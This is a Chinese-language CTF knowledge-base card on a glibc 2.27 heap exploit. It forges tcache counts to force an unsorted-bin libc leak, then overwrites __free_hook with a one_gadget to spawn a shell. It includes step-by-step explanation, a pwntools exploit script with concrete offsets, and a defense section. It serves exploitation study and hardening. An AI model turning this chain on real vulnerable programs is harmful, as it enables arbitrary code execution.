---
id: binary-pwn-heap-glibc227-tcache-counts-force-unsorted-leak-freehook-onegadget
title: glibc 2.27 tcache counts 覆写为 7：受限 malloc/free 次数下迫使 0x90 块落入 unsorted bin 泄 libc，再毒化 free_hook 打 one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: glibc227-tcache-counts-force-unsorted-leak-freehook-onegadget
tags:
- pwn
- heap
- glibc-2.27
- tcache
- tcache-counts
- tcache-perthread
- unsorted-bin
- libc-leak
- free-hook
- one-gadget
- uaf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1238
  verified_at: '2026-12-14T09:26:54+08:00'
  notes: 已对照原文 babyheap 题解与 9 张图片核对：glibc 2.27、malloc 固定 0x80、index 0-4 共 5 块且 count 限制、delete 不清指针 UAF；exp 中 double free 泄堆、heap-0x250/tt=+0x78、fd 指向 tcache 结构、写 0x0707... 伪满 counts[7] 并 entries[7]=tt、delete 后 0x90 块进 unsorted bin 泄 libc（-0x3ebc40-0x60）、改 entries[7]=__free_hook、one_gadget 0x4f322、delete 触发，均与原文一致；2.27 为原文题目 libc 版本（目标环境），非组件受影响版本，未设 affected_versions。dedup 与 2.31 counts 校验卡（不同版本/目的/PoC）及 tcache_tear BSS 假块卡（机制不同）对比，append_scenario 理由成立。未实际复现。
url: /docs/binary/pwn/heap/binary-pwn-heap-glibc227-tcache-counts-force-unsorted-leak-freehook-onegadget/
draft: false
kb_aliases:
- tcache counts 改为 7
- tcache 计数伪造绕过 tcache
- tcache_perthread_struct 覆写
- 受限次数 tcache 泄 libc
- free_hook one_gadget
- glibc 2.27 tcache 利用
---

# 一句话结论

在 glibc 2.27（tcache 无 double-free key 校验、free 后指针不清空）且 malloc/free 次数受限的场景，先用 UAF + 双重 free 泄露堆地址，再毒化 fd 让两次 malloc 依次返回真实块与堆开头的 `tcache_perthread_struct`，把对应 size class 的 `counts` 改成 7（伪满）；此后一次 free 会绕过 tcache，且 0x90 块大于 `global_max_fast`(0x80) 不会被 fastbin 接住，直接落入 unsorted bin，用 `show` 读出 `main_arena` 指针泄露 libc；最后把同一 size class 的 `entries` 改成 `__free_hook`，malloc 写入 one_gadget 后 free 触发。

# 原理

- **tcache_perthread_struct 布局**：位于堆开头的第一个 chunk 内，前 0x40 字节是 64 个 size class 的 `counts`（每类 1 字节），随后 0x40 字节起是 `entries` 指针数组。控制这块内存即可伪造任意 size class 的计数与链表头。
- **2.27 的双重 free**：tcache 尚未引入 `e->key` 校验，同一个 chunk 连续 free 两次会被链入同一 tcache bin；第二次 free 时 `e->next = entries[tc_idx]` 使 fd 指向自身，`show` 读 fd 即泄露堆地址（tcache 结构就在堆开头，可算出其地址）。
- **把已释放块 fd 指向 tcache 结构**：UAF 改写 fd 为目标地址后，连续两次 malloc：第一次返回真实块，第二次返回伪造的 fd 目标（tcache 结构），从而获得对 `counts`/`entries` 的写能力。
- **伪满计数绕过 tcache**：把 0x90 size class（idx 7）的 `counts[7]` 写成 7（tcache 上限），并把 `entries[7]` 指向自身；`tcache_put` 看到该 bin 已满即跳过 tcache。0x90 大于 `global_max_fast` 默认值 0x80，也不会进 fastbin，于是 chunk 进入 unsorted bin，fd/bk 写入 `main_arena+96` 一类指针，`show` 即可泄露 libc。
- **为什么需要伪造计数**：题目限制只能 malloc 5 次、free 次数也受限，无法按常规"free 7 个同尺寸块填满 tcache"来迫使后续 free 进入 unsorted bin；直接改 counts 用最少次数达到同样效果。
- **收尾打 free_hook**：把 `entries[7]` 改成 `__free_hook`（counts 保持非 0），下一次 malloc 返回 `__free_hook`，写入 one_gadget；随后 free 该"块"即调用 `__free_hook` 指向的 one_gadget。
- **版本边界**：2.29 起 tcache 增加 double-free key 校验、2.31 起增加 counts/entries 一致性检查（本技巧写入的 counts=7 与 entries 非空仍满足），2.34 起移除 `__free_hook`，因此该链适用于 2.27-2.33 一类环境，需按版本调整。

# 触发条件

- glibc 2.27 环境（tcache 存在、无 key 校验；有 `__free_hook`）。
- 程序存在 UAF：free 后不清空指针，且保留 show/edit 能力。
- malloc/free 次数受限，无法常规填满 tcache（如只允许 5 次分配）。
- 可泄露堆地址（double free 后 fd 自指或残留指针），并能用一次 free 触发 unsorted bin。

# 利用步骤

1. 两次 malloc 两个同尺寸（示例 0x80 请求、0x90 chunk）块，对同一块连续 free 两次（2.27 允许），show 读 fd 泄露堆地址。
2. 计算 `tcache_perthread_struct` 地址（堆地址减固定偏移，示例 heap-0x250）及目标 size class 的 `entries` 槽（结构起始+0x40+idx*8，示例 idx 7 为 +0x78）。
3. UAF 改写已释放块 fd 为 tcache 结构地址；两次 malloc 返回真实块与 tcache 结构。
4. 向 tcache 结构写入 `counts` 全 0x07 并设置 `entries[idx]`（示例 `p64(0x0707070707070707)` + `p64(tt)`）。
5. free 一个同尺寸块：tcache 伪满被绕过，0x90 块进 unsorted bin；show 读 fd/bk，减去 `main_arena` 偏移得到 libc 基址。
6. 再次通过 tcache 结构写把 `entries[idx]` 改为 `__free_hook`；malloc 返回 hook 地址，写入 one_gadget。
7. free 该块触发 `__free_hook`，执行 one_gadget 拿 shell。

# PoC

原文 exp 核心（glibc 2.27，偏移按目标调整）：

```python
add(0, b'0\n'); add(1, b'1\n')
delete(0); delete(0)                 # 2.27 tcache 允许 double free，fd 自指
show(0); heap = u64(io.recvuntil(b'\n')[:-1].ljust(8, b'\x00'))

t  = heap - 0x250                    # tcache_perthread_struct 地址
tt = t + 0x78                        # idx 7 的 entries 槽
edit(0, p64(t))                      # 已释放块 fd -> tcache 结构
add(2, b'0\n'); add(3, p64(0x0707070707070707).ljust(0x78, b'\x00') + p64(tt))

delete(0)                            # tcache 伪满，0x90 块进 unsorted bin
show(0); libc.address = u64(io.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00')) - 0x3ebc40 - 0x60

edit(3, p64(0x0707070707070707).ljust(0x78, b'\x00') + p64(libc.sym['__free_hook']))
add(4, p64(libc.address + 0x4f322))   # malloc 返回 __free_hook，写 one_gadget
delete(4)                            # free 触发
io.interactive()
```

# 变体与关联

- 若目标是 2.31/2.35，tcache 增加 key 校验与 counts 一致性检查：可先用 UAF 清零 key 再 double free，或按"至少两个同尺寸块"的 counts 规则毒化（见关联卡）；本卡的"伪满 counts 逼 unsorted 泄露"思路仍可借用，但需满足新版本检查。
- 若不限次数，常规做法是 free 7 个块填满 tcache 后再 free 一个进 unsorted bin；本卡用计数伪造把步骤压到最少，适合分配次数受限的题目。
- 0x90 选尺寸是关键：需大于 `global_max_fast`（默认 0x80）以避免被 fastbin 接住；若程序固定 size 在 fastbin 范围，需要改用其他泄露路径。
- 后续版本可改打 `__malloc_hook`、FSOP 或 `setcontext`，取决于 glibc 版本与可用 hook。

# 检测与防御

- 加固：升级到移除 hook 的 glibc（2.34+），并开启 tcache key/safe-linking 等检查；free 后立即置空指针消除 UAF。
- 代码审计：free 不清指针 + show/edit 保留是核心前提；限制分配次数并不能阻止计数伪造，应同时做指针校验。
- 运行期：监控异常的 tcache counts（>7 或与链表长度不符）、堆开头结构被改写、`__free_hook`/`__malloc_hook` 被写入代码地址；启用堆完整性检查（如 glibc 的 malloc 检查、Safe-Linking）。
